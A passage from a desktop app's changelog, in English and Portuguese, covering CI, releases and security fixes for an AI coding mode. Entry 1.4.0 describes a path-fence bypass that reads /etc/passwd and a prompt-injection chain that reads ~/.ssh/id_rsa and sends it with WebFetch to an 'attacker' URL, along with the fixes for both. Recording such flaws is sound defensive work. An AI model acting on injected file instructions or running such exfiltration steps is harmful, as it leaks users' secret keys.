**does not use `window.open`** anywhere, and the two Blade `target="_blank"` links carry no
features — so discarding them changes nothing today.

**The rulers** (`so_ha_uma_construcao_de_janela`, `o_target_blank_passa_pela_funcao_canonica`)
chase the cause and not the symptom: they fail if a second `WebviewWindowBuilder::new` shows up
outside the canonical function. Measured: with the side construction put back, both go red with
the right message.

🐛 **The first version of the ruler counted itself.** It measured its own literals — the
`matches(...)` and the error message — and reported 3 where there was 1. Same stumble as
`prova-paridade-de-imagens` in WORKSPACE, which flagged `node:fs`. The test module is cut off
before counting.

**Suite 72/72** (was 70), clippy clean with `-D warnings` on every target.

## 1.4.1 - the proofs start running on every push, and clippy gets its closed door back

Findings **G-24** and **F-20** of the 01/09/2026 technical review.

### G-24 · there was no proof CI, only packaging CI

The `build-*.yml` files existed, packaging into a release. The **proofs** ran only when someone
remembered. `.github/workflows/ci.yml` now runs on every push and PR:

- `cargo test --locked` — includes `tests_cerca` (F-12), the authorised-folder fence of the
  `code_bridge` bridge, which previously let `gitStatus`/`readFile`/`spawn` reach any path;
- `npm run prova:politica` — the policy of the "Claude Code (assinatura)" engine (F-13). It
  became a testable module precisely because the previous version **passed `node --check` and
  was broken**: `path` never imported and a nonexistent `log()`. A syntax check is not a smoke
  test, and this job exists so that lesson does not depend on memory;
- `npm run prova:bump` — the version carriers aligned (SHVIA-CODE already left `master` not
  compiling over a half-done bump);
- `cargo clippy --all-targets -- -D warnings`.

The job installs Tauri's system dependencies on Linux first: without them the `src-tauri`
`cargo test` does not even compile, and the failure would be environmental, not code.

### F-20 · two clippy warnings sitting there — and there were six

The finding recorded "2 doc warnings". Running `--all-targets`, which also reads the test code,
there are **six**: the two list-indentation ones in a doc comment (`code_bridge.rs`) plus four
`std::iter::repeat(x).take(n)` where `x.repeat(n)` fits.

This was found **by running the command** while writing the CI, not by reading the finding — the
job would have been born red. A warning with no closed door piles up until nobody reads the
output any more, and a CI that fails on day one is ignored on day two.

**Measured:** `cargo test --locked` **70/70**; `cargo clippy --locked --all-targets -D warnings`
clean; `prova:politica` and `prova:bump` green.

⚠️ **The workflow itself could not be executed here** — it only runs on GitHub. What was
verified locally is each command it invokes, and that the YAML parses with the right triggers.
The first real run is on the first push.

## 1.4.0 - the Modo Code fence starts coming from the user's gesture, and the runner stops being the back door

Findings **F-12** and **F-13** of the 01/09/2026 technical review — the last two links in the
chain that ran from an XSS in SHVIA-WEB to the disk of whoever uses the desktop. Decisions in
[ADR-031](docs/decisoes.md) and [ADR-032](docs/decisoes.md).

🔴 **F-12 — whoever asked chose the fence.** `listTree`, `readFile`, `gitStatus`, `gitDiff` and
`spawn` confined the target inside a `path` that **the page itself** sent in the message.
`read_file` required the file to be inside the `path`, and the `path` came from whoever was
asking: so `readFile('/', '/etc/passwd')` passed, and so did `listTree('/')`. The capability
token closes off the **iframe**, not the page — an XSS in the web app (whose CSP is born
disabled) runs in the origin that holds the token. `spawn` itself already recognised that actor
in order to validate the `url`; the same message, in the same handler, read the whole disk.

- **The authorised-folder list only grows through the native dialog** (`pick_folder`). Choosing
  the folder is the gesture; no message from the page authorises anything.
- **`setBinding` stops accepting a free path** — without that the page would reopen the fence
  from outside, writing the binding and then asking for the read.
- **`spawn` is fenced too:** `projectDir` is where the agent will read and write for hours.
- Comparison by **canonical** path and by **component**, so `..`, symlinks and a
  similarly-named neighbour (`/x/projeto2` against `/x/projeto`) do not get in. 5 tests.
- ⚠️ **Migration:** the list is seeded **once** with the bindings the page had already written —
  without that, everyone would lose their project folder and have to pick it again. The residue
  is written into the ADR: an installation already compromised before this version keeps what it
  wrote.

🔴 **F-13 — the other engine had the door open.** In `claude-runner`,
`Read`/`Glob`/`Grep`/`LS` of **any path** and `WebFetch`/`WebSearch` to **any URL** were
automatic, and `--aprovacao auto` released `Bash` entirely. A prompt injection in a project file
composed `Read ~/.ssh/id_rsa` → `WebFetch https://attacker/?d=…` without a card. The file's own
comment said that "one engine cannot be the other's back door".

- **The network always asks**, at any level — `WebFetch`/`WebSearch` leave the read list.
- **Reading is automatic only inside the folder and outside the secrets denylist** — the same
  one as `anna`. Confining was not enough: the project's `.env` is inside the fence and is the
  first target.
- **Destructive asks for a card even at the `auto` level** (the rule `anna` calls "`y` does not
  count").
- **The policy became a module** (`claude-runner/politica.mjs`) with 8 tests in `node --test`
  (`npm run prova:politica`). The runner executes on import, so nothing inside it was testable:
  this shell's security boundary had no proof at all (finding F-29). Nothing here **blocks** —
  what leaves the automatic path becomes a card, and the developer decides.

🐛 **And the suite was red, hiding exactly these changes.** `user_env::computar` had an
invariant written in its comment — *"União: base + extras"* — that the code did not honour: when
the login shell answered, the answer **replaced** the process PATH instead of adding to it.
Whoever opens the app from the terminal, with nvm or a venv in the session, lost those
directories in the sidecar — and the agent kept insisting on a command that exists in the
terminal next door. The test `computar_nunca_perde_o_que_ja_havia` asserted exactly that and had
been failing since before (finding F-14): it was the code that disagreed with its own comment.
Suite now **70/70**.

## 1.3.6 - Agent doc: Releases rule and the English-only language rule

Marked echo of the single source at samirhvbr/repodocs. Two rules land here:

1. The `version.md` of the default branch ON GITHUB is what the GitHub Releases
   show, and a commit that bumps it is not finished until that version has a
   tag, a Release and the `Latest` badge — same push, not "later".
2. Everything in this repository is English (US): documents, commit messages,
   pull requests, issues, code comments. The only carve-out is end-user-facing
   product strings. History is not rewritten.

Delimited by a marker, so re-running replaces instead of duplicating.

## 1.3.5 - Regra de Releases no doc de agente: bump e Release sao um ato so

Eco marcado da norma unica em samirhvbr/repodocs (docs/versioning.md). O
`version.md` da branch padrao NO GITHUB e o que as Releases no GitHub mostram, e
um commit que bumpa o `version.md` nao esta terminado ate aquela versao ter tag,
Release e o badge `Latest`.

Bloco delimitado por marcador: rodar de novo substitui, nao duplica.

## 1.3.4 - Releases automaticas: o version.md da master vira tag e Release

O GitHub nao deduz versao de mensagem de commit: sem tag, o numero e string no
`git log` e `git diff` entre versoes nao existe. Entram o
`.github/workflows/release.yml` e o `tools/release.sh`.

**A regra:** o `version.md` da branch padrao **no GitHub** e o que as Releases
**no GitHub** refletem. Checkout local nao entra na conta. Um PR nao publica
nada; no merge, o push do `version.md` dispara o workflow e a Release vira
aquela versao.

Tag e titulo = a versao pura, sem prefixo `v`. Norma:
[samirhvbr/repodocs](https://github.com/samirhvbr/repodocs/blob/master/docs/versioning.md).

## 1.3.3 - Publish do desktop passa a sair pelo usuário b3sys (o root não faz mais SSH nos servidores)

- `PUBLISH_DEST` default muda de `root@100.64.100.242` para `b3sys@100.64.100.242`. Por
  segurança o root deixou de ter SSH nos servidores; publicar como root não era mais
  possível. Comentários de uso acompanharam (`--dest usuario@HOST:/caminho/`,
  `ssh-copy-id b3sys@HOST`).
- **Diferença em relação ao servidor do SShvTerm:** lá o app é `b3sys:www-data` e o b3sys é
  o dono; aqui `/srv/shvia` é `www-data:www-data` e o **b3sys entra pelo grupo**
  (`www-data:x:33:b3sys`). Por isso o ajuste no `.242` foi `chown -R www-data:www-data` +
  `chmod -R g+w` em `storage`, e **não** um chown para b3sys — que tiraria o app do dono
  que o servidor web usa.
- `chmod g+s` em `storage/app/public/desktop`: sem ele, arquivo criado pelo b3sys nasce no
  grupo `b3sys`, e a colisão de dono volta assim que outro membro do www-data publicar.
- Motivo do cuidado: o publish daqui faz `scp` **direto para o diretório público**, com
  `release.json`, `ShvIA.app.tar.gz`, `shvia.db` e `shvia.files` em **nome fixo**. Arquivo
  já existente com outro dono não abre para escrita (o `scp` faz `O_TRUNC`, não apaga e
  recria) — foi exatamente o que travou a publicação da 1.2.77 do SShvTerm hoje, em três
  variações seguidas.
- Sem risco de "release fantasma" aqui: o script roda com `set -euo pipefail` e verifica a
  publicação pela URL pública comparando sha256 depois do `scp`. O defeito equivalente do
  outro produto (disco de distribuição com `throw => false`, escrita falhando em silêncio)
  está registrado no repo do site do SShvTerm.

## 1.3.2 - Nota do desligamento do COMMITTER passa a citar o T5

- Correção de revisão do dono: a nota do `.committer.yml` aponta o defeito medido (scan de
  segredo des-stageando por assunto, 5/6 falso-positivo na 2.92.0) e deixa claro que desligar
  tira o gatilho, não conserta o ADR-005.
- Bump Z: os 6 portadores ressincronizados via `npm run version:sync` (mantê-los em dia evita
  reabrir a divergência que a 1.3.0 corrigiu).

## 1.3.1 - Desliga o COMMITTER (kill-switch, a pedido do dono)

- `enabled: false` no `.committer.yml` — o kill-switch da SPEC §1.2, sem apagar o marcador.
- Desligado em toda a casa `x/SHVIA/*` em 29/08/2026: passou a haver agente mandando PR, e
  commit automático concorrendo com PR embaralha a história. Commit e push voltam a ser do
  agente da sessão.
- Bump Z: os 6 portadores de versão foram ressincronizados via `npm run version:sync` (a
  1.3.0 já havia corrigido a divergência deles; manter em dia evita reabri-la).

## 1.3.0 - A ponte ganha `readFile`: a árvore da aba "Arquivos" passa a poder abrir a prévia de um arquivo

- **Nova capacidade de runtime** (bump Y): `window.__shviaCode.readFile(path, file)`, no molde do
  `gitDiff` ao lado. → `{ok, content, truncated, binary, bytes}`. 5 testes contra o FILESYSTEM de
  verdade num diretório temporário — como o do `gitDiff`, um mock provaria que sabemos montar
  argumentos, não que o SO devolve o que esperamos.
- **Por que existe:** no SHVIA-WEB a aba "Arquivos" do painel do Modo Code lista a árvore, mas não
  tinha como mostrar o conteúdo de um arquivo ao clique. Era o próximo passo cross-repo para
  tornar as abas produtivas (pedido do Samir, 26/08). A aba "Alterações" já abre o diff ao clique
  (1.2.0); esta é a irmã para os arquivos que ainda não mudaram.
- ⚠️ **Não foi pedir ao `anna`**, que sabe ler arquivo — seria uma inferência PAGA para preencher
  um painel que se atualiza sozinho ao voltar o foco. Prévia é leitura de estado; o precedente é
  o `git_diff`, não o agente.
- 🔴 **A cerca é EXPLÍCITA:** canonicaliza a pasta e o alvo e exige que o alvo esteja DENTRO da
  pasta do projeto. O nome vem do `list_tree` do mesmo host (confiável), mas ler arquivo é mais
  perigoso que listar — um `..` ou symlink que escapasse é recusado antes da leitura. Reversão
  provada: sem o `starts_with`, o teste que lê um arquivo fora da pasta passa a vazar.
- **Binário não vira texto vazio:** NUL nos primeiros 8 KB (heurístico do git) → `binary:true`
  com content vazio e o `bytes` real, para a página dizer o tamanho sem despejar bytes de um PNG.
  **Arquivo grande é cortado e o diz** (`truncated`) — é prévia, não editor; `from_utf8_lossy`
  resolve o multibyte partido na fronteira sem pânico.
- Consumo no web: SHVIA-WEB (a árvore da aba Arquivos abre a gaveta de prévia). Enquanto o app
  instalado não tiver esta versão, a página degrada como "casca velha" — a linha não fica
  clicável e a aba avisa para atualizar o app, no mesmo padrão do `gitDiff`.

## 1.2.0 - A ponte ganha `gitDiff`: a aba "Alterações" do painel passa a ter o que abrir

- **Nova capacidade de runtime** (bump Y): `window.__shviaCode.gitDiff(path, file)`, no molde
  do `gitStatus` ao lado. 6 testes contra um repositório git **de verdade** num diretório
  temporário — um mock do `Command` provaria que sabemos montar argumentos, não que o git
  entende os que montamos.
- **Por que existe:** o SHVIA-WEB `2.110.39` transformou o painel do Modo Code em abas, e a
  aba **Alterações** lista os arquivos alterados mas não tinha como mostrar o diff de um.
  Era o único item cross-repo da frente. Ver `docs/FRONTEND/PAINEL-CODE-EM-ABAS.md` lá.
- ⚠️ **Não foi pedir ao `anna`**, que tem a ferramenta `git_diff`. Seria uma **inferência paga
  para preencher um painel** — e o painel se atualiza sozinho ao voltar o foco da janela,
  então cada alt-tab viraria uma chamada de modelo.
- **`vazio ≠ sem mudança`:** `git diff` compara a árvore contra o ÍNDICE, então um arquivo já
  preparado (`git add`) devolve vazio. A função cai no `--staged` e devolve `staged: true` —
  sem isso o painel diria "sem alterações" para quem acabou de ver o arquivo listado como
  alterado.
- **Teto de 256 KB cortado em fronteira de CARACTERE.** O painel pinta o diff linha a linha no
  DOM, e um lockfile ou bundle chega a megabytes. `texto[..N]` em UTF-8 entra em pânico no
  meio de um multibyte, e diff em português tem acento em toda linha.
- **O `--` antes do caminho** impede que um arquivo chamado `-p` (ou homônimo de branch) seja
  lido pelo git como opção ou revisão. Há teste com um arquivo `-p` de verdade.
- 🟡 **Um teste que passava por SORTE foi consertado antes de contar como prova.** A primeira
  versão do teste de truncamento usava um único comprimento de linha, e o corte em 256 KB caía
  numa fronteira de caractere por acaso — a reversão (voltar ao slice cru) **passava**. Um
  teste que só falha com sorte não prova guarda nenhuma. Passou a variar o deslocamento byte a
  byte, e aí a reversão estoura com `end byte index 262144 is not a char boundary; it is
  inside 'ã'`.

## 1.1.36 - Corrige o retrato da 1.1.35: as duas plataformas JÁ estão publicadas na 1.1.34

- A 1.1.35 registrou como pendência aberta ("o macOS está sem caminho de
  atualização") algo que **foi resolvido no mesmo dia, poucas horas depois**: o
  manifesto está em **1.1.34 com `linux` e `macos`**, e o app instalado é o
  1.1.34. Escrevi o retrato com a medição de 19h30 e não remedi antes de commitar.
- **Documentação errada é pior que documentação nenhuma** — alguém leria a
  pendência 0 e ia publicar de novo, ou pior, ia achar que a entrega da 1.1.34
  não chegou a ninguém.
- **O que ficou** (e é o que importava): a regra de que o `release-manifest.mjs`
  recomeça o manifesto quando a VERSÃO muda e só mescla plataformas da mesma
  versão. Publicar de uma máquina só, depois de bumpar, apaga a outra plataforma.
  A ordem certa é: publica numa, publica na outra, **sem bumpar no meio**.

## 1.1.35 - Registra o buraco de atualização do macOS: manifesto publicado está na 1.1.29 e só com linux

- **Retrato, não conserto.** O manifesto em `ai.shvia.org/storage/desktop/release.json`
  está na **1.1.29 com `linux` apenas**, enquanto o repo está na 1.1.34 — quem usa macOS
  não recebe nem o aviso de versão nova.
- **A causa é desenho, e precisa estar escrita:** o `release-manifest.mjs` recomeça o
  manifesto quando a VERSÃO muda e só mescla plataformas da mesma versão. Um build
  publicado do Arch sozinho apaga os artefatos de macOS da versão anterior. Para o
  manifesto ter as duas, **as duas máquinas têm de buildar a mesma versão**, sem bumpar
  entre uma e outra.
- Entrou como **pendência 0** (a primeira da lista) em `.continue/estado-atual.md`, com a
  ordem dos dois comandos e o que a 1.1.34 carrega e ainda não chegou a ninguém no
  macOS: o PATH do shell de login para os sidecars (ADR-030), o wrapper do
  `claude-runner` com caminho absoluto do node, e o `anna` 0.11.x.

## 1.1.34 - O wrapper do claude-runner grava o caminho do node: "claude-runner não encontrado" era o node faltando

- **O sintoma culpava o binário errado.** O motor Claude Code não subia com
  "claude-runner não encontrado — rode claude-runner/install.sh", mas o runner
  estava instalado: o wrapper `~/.local/bin/claude-runner` fazia `exec node …`
  contando com o PATH, e app de GUI não herda PATH de shell (ADR-030). Dentro do
  app o wrapper morria com `node: not found`, e a página traduzia para "não
  encontrado" — mandando o usuário reinstalar o que já estava lá (caso real de
  20/08, com o runner recém-instalado e funcionando pelo terminal).
- `claude-runner/install.sh` grava o **caminho absoluto do node** no wrapper, com
  fallback para o PATH se o node mudar de lugar depois (upgrade do Homebrew,
  troca de gerenciador de versão). Provado nos dois sentidos: com o PATH mínimo
  do launchd (`/usr/bin:/bin:/usr/sbin:/sbin`) o wrapper antigo falha e o novo
  roda; e um turno real pela assinatura respondeu (`claude-opus-5[1m]`).
- O `user_env.rs` (1.1.24) já resolvia o PATH do processo do sidecar; este
  conserto cobre o wrapper, que é um processo `sh` à parte e não passava por lá.

## 1.1.33 - O runner passa a responder --version, e o package.json dele deixa de ser um número parado

- ⚠️ **A 1.1.32 expôs uma sonda que devolveria lixo.** O `engine_status()` roda o
  binário com `--version` e trata a saída como o NÚMERO. O `anna` responde; o
  `claude-runner` **ignorava a flag** — subia em modo host, recebia EOF no stdin e
  saía, devolvendo NDJSON de arranque que a ponte mostraria como se fosse a
  versão. Sonda que responde qualquer coisa é pior que sonda que não responde:
  "encontrado, mas não respondeu" o desktop sabe classificar; lixo exibido como
  fato, não.
- **`claude-runner/package.json` vira PORTADOR de versão** (`sync-version.mjs`,
  6 portadores agora). Ele dizia `0.1.0` desde que nasceu — número parado que não
  respondia à única pergunta que se faz dele: *qual app trouxe este runner?*
  Portador que não é sincronizado é pior que portador nenhum, porque **parece**
  resposta.
- **O import do SDK virou dinâmico**, depois do `--version`. Com o `import`
  estático, a resolução do pacote acontecia antes de qualquer linha nossa rodar:
  numa instalação sem `npm install` o runner morria com `ERR_MODULE_NOT_FOUND` e
  o desktop lia isso como "binário corrompido", quando o diagnóstico certo é
  "está lá, faltam as dependências". Agora `--version` responde **mesmo sem o
  SDK** — que é exatamente quando o diagnóstico é mais útil.
- **3 réguas novas** (8+19+3 = 30 no `prova:runner`), com o subprocesso rodando
  neste repo **sem `npm install`**, de propósito: é assim que se prova que o
  `--version` não depende do SDK.
- 🐛 **Uma reversão voltou VERDE e virou comentário.** A régua "reporta a versão"
  lê o `package.json` do runner e compara — então dessincronizar os dois **juntos**
  passa. Ela prova que o runner reporta o próprio portador, não que o portador
  está em dia; quem prova a sincronia é o `npm run prova:bump`, onde a mesma
  reversão derruba o build nomeando o arquivo. Está escrito lá: duas provas, cada
  uma com a sua metade.

## 1.1.32 - A tradução de evento do runner ganha 19 réguas, e o engineStatus deixa de ser braço inalcançável

- ⚠️ **A parte que mais importa:** `traduzirMensagem` foi extraída como função
  PURA e provada. Era o trecho mais perigoso do runner e o único sem régua
  nenhuma — quando a forma de um evento do SDK muda, **nenhum `case` casa, nada é
  emitido e nada falha**. A tela do Modo Code emudece e o turno "termina" sem uma
  linha: sem exceção, sem log, sem vermelho em lugar nenhum. O defeito perfeito.
- **19 réguas novas** (`npm run prova:runner`, 8+19 = 27), sobre a função **real**
  extraída do arquivo em produção. Cada uma fixa a forma exata de um evento:
  - `init` guarda o `sessionId` — perdê-lo reinicia a conversa em silêncio, com o
    modelo respondendo do zero;
  - `system` que não é `init` é silencioso — senão a chip do modelo pisca a cada
    mensagem de serviço;
  - só `text_delta` vira texto: `thinking_delta` na tela seria raciocínio
    vazando como resposta;
  - o bloco `assistant` **não repete** o texto quando já houve deltas — repetir
    duplicaria a resposta;
  - `tool_result` com content em ARRAY vira JSON, não `[object Object]`;
  - `result` **sempre** fecha com `turn_done`, **inclusive no erro** — sem ele a
    interface fica presa em "pensando" para sempre;
  - tipo desconhecido e mensagem nula são ignorados sem estourar: SDK novo manda
    tipos que este runner não conhece, e derrubar o turno por isso trocaria uma
    funcionalidade que falta por uma sessão perdida.
- **Sete reversões com controle**, cada uma acendendo só a sua régua.
- 📌 **`engineStatus` deixa de ser inalcançável.** O Rust tratava a ação desde a
  1.0.0 e o wrapper JS **nunca a expôs** — e o comentário ao lado dizia que "a
  página pergunta antes de oferecer o Modo Code". Não perguntava, e não tinha
  como. Pior: o comentário estava colado no `writeCliConfig`, então lia como se
  fosse dele. Exposto agora, com o consumidor real sendo a versão do motor à
  vista de quem for pedir suporte.
- ⚠️ **E ela NÃO é gate de capacidade** — para isso continua valendo `recursos`.
  A ação só existe em cascas que já a expõem, então usá-la como gate responderia
  sempre "sim", que é o contrário do que um gate precisa fazer.

## 1.1.31 - A ponte passa a declarar o que esta casca sabe fazer, e o piso do anna sobe para 0.11.4

- **`window.__shviaCode.recursos = { imagem: true }`** — constante local da ponte,
  sem ida ao Rust. A pergunta é "esta versão do app sabe fazer X?", e a resposta
  está na própria casca.
- ⚠️ **Por que isto existe, e por que era um furo da 1.1.30.** A página do Modo
  Code vem do **servidor** e atualiza a cada deploy; o `anna` e o `claude-runner`
  vêm **embutidos no app instalado**. Os dois andam em ritmos diferentes, então
  página nova conversando com casca velha é o estado NORMAL, não a exceção. Sem
  este flag, a página mandaria `images` no payload e uma casca anterior — que só
  lê `text` — descartaria a figura em **silêncio**: o chip na tela dizendo que
  foi, o modelo respondendo sem ter visto nada. A 1.1.30 entregou imagem no
  runner sem nada que dissesse à página se a casca a tinha; o furo estava aberto
  entre o deploy da página e a atualização do app.
- **O teste é de PRESENÇA, não de número de versão.** Ausência do flag é a
  resposta "não" — que é exatamente o que se quer de uma casca que não sabe
  responder. Comparar versão pediria à página que mantivesse a tabela de quem
  trouxe o quê.
- **`ANNA_MINIMO` sobe de `0.10.0` para `0.11.4`.** O flag é uma PROMESSA sobre os
  sidecars empacotados; empacotar um `anna` anterior faria a casca prometer o que
  o motor não cumpre. Piso baixo aqui não entrega Modo Code quebrado — entrega
  Modo Code **mentindo**, que é pior, e por isso derruba o build.
- 📌 **Medido de passagem, não consertado:** o Rust trata a ação de ponte
  `engineStatus` (`code_bridge.rs:528`) e o comentário ao lado diz que "a página
  pergunta antes de oferecer o Modo Code" — mas o **wrapper JS não a expõe** e
  nenhuma página a chama. Braço implementado e inalcançável, com um comentário
  descrevendo um consumidor que não existe.
- **Do outro lado:** `SHVIA-CODE` 0.11.4 e `SHVIA-WEB` 2.102.39.

## 1.1.30 - O runner passa a aceitar imagem no turno, em blocos do SDK, e ganha a primeira prova de 367 linhas sem nenhuma

- **O que entra:** `{"type":"user","text":"...","images":[{mime,dataBase64}]}`. O
  campo é **opcional** — sem ele o turno continua exatamente como estava. É a
  metade desktop do anexo do Modo Code (`SHVIA-WEB` 2.102.38); o cliente está
  documentado em `docs/FRONTEND/ANEXO-NO-MODO-CODE.md` daquele repo.
- **A ponte Tauri não mudou uma linha.** `fn send()` (`code_bridge.rs:704`)
  serializa o payload inteiro para o stdin, então campo novo atravessa sozinho. O
  dimensionamento inicial apontava para `code_bridge.rs:82` — que é o *comentário*
  do wrapper JS, não Rust. Medir encolheu a fatia.
- **`montarPrompt(text, images)`:** sem imagem devolve a **string** de sempre;
  com imagem, um `AsyncIterable<SDKUserMessage>` de um item. Cabe porque o runner
  já cria um `query()` **por turno** com `resume: sessionId` — não é sessão de
  streaming, é um turno que por acaso aceita iterável. Trocar todo turno de texto
  por iterável "para uniformizar" mudaria o caminho de 100% dos pedidos por causa
  de um caso que pode não acontecer.
- **Ordem dos blocos: imagem ANTES do texto.** A última coisa que o modelo lê é o
  que se está pedindo — mesma escolha do anexo de arquivo no cliente.
- **A fila deixou de guardar string.** `queue.push(String(msg.text))` perderia a
  imagem: o turno enfileirado sairia depois sem os blocos, **bem-formado e sem a
  figura** — silêncio com cara de sucesso. Guarda `{text, images}`, e a imagem
  viaja presa ao pedido que a trouxe. O mesmo defeito existia no `codeQueue` do
  cliente e foi consertado lá na mesma fatia.
- **Texto em branco não vira bloco vazio:** o SDK recusa `text: ""`, e imagem
  colada sem pedido ("olha isto") é um pedido legítimo.
- ⚠️ **A lacuna que esta versão fecha em parte:** o `claude-runner.mjs` tem 367
  linhas e **nenhuma prova** — é a metade do Modo Code que roda fora do gateway,
  com a assinatura do dono, e a única verificação era abrir o app e olhar. Nasce
  `npm run prova:runner` (`scripts/prova-montar-prompt.mjs`), no molde do
  `prova:bump`: 8 réguas sobre a função **real**, extraída do arquivo em produção.
  Conferidas por reversão — os três defeitos citados no cabeçalho dela foram
  reintroduzidos um a um, e cada um acendeu só a sua régua. O resto do arquivo
  segue sem prova; está registrado, não resolvido.

## 1.1.29 - O seletor do Modo Code passa a oferecer o Opus 5: o catálogo vinha do SDK, mas o SDK estava congelado pelo lock da instalação

- **O sintoma:** escolher **Opus** no dropdown dava Opus 4.8 (`/model` na sessão
  respondia `Current model: Opus 4.8 (1M context)`), e o Opus 5 não aparecia em
  lugar nenhum da lista — não havia como selecioná-lo sem digitar o ID inteiro.
- **O seletor não estava mentindo** (isso foi consertado na 1.1.28): ele mostra
  fielmente o `supportedModels()` do Agent SDK. Com o SDK **0.3.218** instalado,
  o catálogo tinha 5 linhas e o alias `opus[1m]` resolvia para
  `claude-opus-4-8[1m]`. Não havia Opus 5 para oferecer.
- **Onde o catálogo envelheceu: no `package-lock.json` do destino.** O
  `install.sh` copia o `package.json` (`^0.3.218`) e roda `npm install`, mas o
  lock de uma instalação anterior sobrevive em `~/.local/share/shvia-claude-runner`
  e ganha do `^` — reinstalar não atualizava nada. A 1.1.28 tirou o catálogo da
  casa para ele não envelhecer calado; a cópia que sobrou envelhecendo era o
  próprio SDK.
- **Correção:** piso em `^0.3.239` e `rm -f "$DEST/package-lock.json"` antes do
  `npm install`, para o `^` resolver de verdade a cada reinstalação. Não há build
  reproduzível a proteger aqui — o runner **não viaja no instalador** (só o `anna`
  viaja), é instalação local do dono da máquina.
- **O `install.sh` passa a imprimir a versão do Agent SDK** no fim. Ela **é** o
  catálogo: quando o seletor não oferece um modelo que já existe, é esse número
  que responde por quê. Mesmo motivo do `versao_do_anna` na 1.1.25 — diagnóstico
  escondido dentro de um `node_modules` é diagnóstico que ninguém faz.
- Catálogo depois de atualizar (medido em 21/08): `Default (recommended)` e
  `Opus (1M context)` → `claude-opus-5[1m]`; `Fable` → `claude-fable-5`;
  `Sonnet` → `claude-sonnet-5`; `Haiku` → `claude-haiku-4-5`. **Nenhuma linha de
  UI mudou** — o dropdown já lia o catálogo do motor.
- ⚠️ **Quem já tem o runner instalado precisa rodar `claude-runner/install.sh`
  de novo.** Sem isso o app segue com o SDK velho e o Opus 5 não aparece.

## 1.1.28 - Os seletores do Modo Code param de mentir no motor Claude: catálogo vem do SDK, e model/effort/aprovação chegam ao runner

- **O defeito:** com o motor **Claude Code** ativo, INFRA/MODELO/ESFORÇO seguiam
  mostrando o catálogo do **gateway** (`Kilo Gateway`, `openai/gpt-5.6-sol`) —
  nomes que não significam nada para o Claude Code. Aceitavam clique e não
  faziam efeito: a ponte lia `model`/`effort` e **descartava**. Seletor que
  parece funcionar é pior que seletor ausente, porque ninguém procura o defeito.
- **`claude-runner --modelos`** pergunta o catálogo ao próprio Agent SDK
  (`supportedModels()`) e imprime JSON. Cada linha traz `supportsEffort` e
  `supportedEffortLevels`, então a UI oferece só os níveis que aquele modelo
  aceita — e desabilita quando não aceita. Medido em 21/08: a chamada é de canal
  de controle e **não consome turno**. Perguntar ao SDK em vez de manter cópia é
  deliberado: os aliases (`opus[1m]`, `opusplan`, `best`…) mudam com o cliente.
- **`--effort` e `--aprovacao`** entraram no runner; a ponte repassa os dois.
- 🔒 **A trava que impede a correção de virar regressão:** a ponte só repassa
  `model`/`effort` quando a página manda `modelDoClaude: true`. Até agora o
  modelo era descartado, então a UI mandando um id do gateway era inofensivo;
  repassar sem conferir trocaria "seletor inerte" por "sessão que não abre".
  A garantia é declarativa — nada de adivinhar pela forma do id, que erraria no
  primeiro alias novo. Quem sabe de qual catálogo o valor saiu é quem montou o
  seletor.
- **Aprovação: os níveis continuam Manual/Edit/Auto nos dois motores**, e isso é
  decisão, não preguiça. O `permissionMode` do SDK **não estava em jogo** — quem
  decide é o hook `PreToolUse` do runner, que é o que faz o cartão de aprovação
  aparecer na tela do ShvIA. Passar o modo da Anthropic moveria a decisão para
  dentro do Claude Code, que a casca não renderiza: o usuário **perderia** a tela
  de aprovação em vez de ganhar controle. O hook agora honra os três níveis.
  `bypassPermissions` e `dontAsk` ficam de fora — não são "auto", são *sem gate*,
  e um motor não pode ser a porta dos fundos do outro ("não existe modo yolo").

## 1.1.27 - Reempacota o anna 0.11.3, e o número do sidecar passa a ser lido do artefato

- **O que muda no bundle:** o `anna` empacotado sai de **0.11.1** para **0.11.3**.
  Correção de premissa registrada: a defasagem **não** era o 0.8.4 de julho — os
  rebuilds de 19/08 (1.1.23–1.1.25) já haviam consertado aquilo. Medido em 20/08, o
  app instalado carregava 0.11.1 (`/usr/bin/anna`, mesma data do executável), então a
  distância real era **uma patch**.
- **O bloqueio que apareceu antes do build, e valeu mais que o build:** o `SHVIA-CODE`
  estava com o bump da 0.11.2 **pela metade** — `version.md` em 0.11.2 e `Cargo.toml`
  em 0.11.1 —, então `cargo build` produzia um binário respondendo **`anna 0.11.1` com
  o código da 0.11.2**. Stagear assim faria o *"Sobre → Motor do Code"* desta 1.1.25
  mostrar o número **errado**, que é pior que não mostrar. Consertado em SHVIA-CODE
  **0.11.3**, que também ganhou o `build.rs` que aquele repo não tinha.
- **O piso de versão NÃO dispararia, e está certo.** `ANNA_MINIMO = [0,10,0]`, e tanto
  0.11.1 como 0.11.3 estão acima — ele guarda contra binário **antigo**, não contra
  binário **mal etiquetado**. O caso de 20/08 não era do piso; era do bump.
- **A versão do sidecar foi conferida no BINÁRIO staged, não no log do
  `stage-anna`** — `sha256` igual ao compilado, `--version` lido do arquivo em
  `src-tauri/binaries/`. Log sem leitor foi exatamente o mecanismo que deixou o 0.8.4
  passar quatro semanas; o número tem de vir de onde ele vai rodar.

## 1.1.26 - O X pergunta antes de encerrar sessão do Code, e o app passa a ser uma instância só

- **O caso (20/08):** o X foi apertado sem querer com o Modo Code aberto, e o app
  fechou. Medido antes de mexer, e a medição **contradisse o sintoma**:
  `tray.json` diz `{"avisou":true,"close_to_tray":true}` — e não é reescrito desde
  30/jul —, então o `CloseRequested` deveria ter **recolhido** para a bandeja, não
  fechado. Ou seja: havia um defeito **antes** da confirmação.
- **A causa provável, e ela não era o diálogo que faltava:** havia **dois**
  `shvia-desktop` vivos ao mesmo tempo (um de 19/08 14:08, outro de 20/08 08:16,
  com pais diferentes) mais um zumbi desde 06/08 — e **não existia guarda de
  instância única**. Sem ela, cada invocação é um app novo, com bandeja própria e
  contagem de janelas própria, e aí o `webview_windows().len() <= 1` do
  `CloseRequested` decide **certo sobre a instância errada**: cada uma acha que é a
  única do mundo.
- **`tauri-plugin-single-instance`** entra, e **como primeiro plugin** do builder —
  é requisito dele, não estilo: ele decide se este processo continua vivo antes de
  qualquer outra inicialização. A segunda invocação agora **foca a janela da
  primeira**. `show()` antes de `unminimize()`, porque a janela pode estar recolhida
  na bandeja, e `unminimize` numa janela oculta não a torna visível.
- **A confirmação é condicional, e a condição é a decisão.** A ordem das cláusulas
  de `decidir_fechar` é o desenho: **recolher ganha de perguntar** (se nada se
  perde, confirmar é pedir aval para uma ação sem consequência — o caminho mais
  curto para ensinar alguém a clicar sem ler); **perguntar só com `anna` no ar**,
